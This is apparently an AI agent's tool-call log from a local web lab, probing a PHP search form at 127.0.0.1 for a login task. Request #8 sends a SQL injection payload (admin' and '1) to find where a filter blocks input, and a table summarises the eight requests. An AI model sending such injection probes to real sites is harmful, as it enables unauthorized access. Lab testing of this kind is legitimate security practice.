Content-Type: text/html; charset=UTF-8
Content-Length: 385

You are connected successfully!<br/> User exists: admin<br/>
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #8 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 77 bytes
Duration: 11ms
request #8 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

username=admin%27+and+%271
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1230283113.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:32:03 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /search.php | 200 | 372 | 7ms | 
2 | /search.php | 200 | 372 | 12ms | 
3 | /search.php | 200 | 372 | 17ms | 
4 | /search.php | 200 | 372 | 11ms | 
5 | /search.php | 200 | 77 | 10ms | 
6 | /search.php | 200 | 372 | 11ms | 
7 | /search.php | 200 | 385 | 7ms | 
8 | /search.php | 200 | 77 | 11ms | 

[info] multi-packet summary: requests=8, sent=8, responses=8, filtered=0, errors=0, status=map[200:8]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/7_do_http_request_search_waf_locate2/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/7_do_http_request_search_waf_locate2/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/7_do_http_request_search_waf_locate2/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/7_do_http_request_search_waf_locate2/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/7_do_http_request_search_waf_locate2/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/7_do_http_request_search_waf_locate2/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/7_do_http_request_search_waf_locate2/manifest.json)
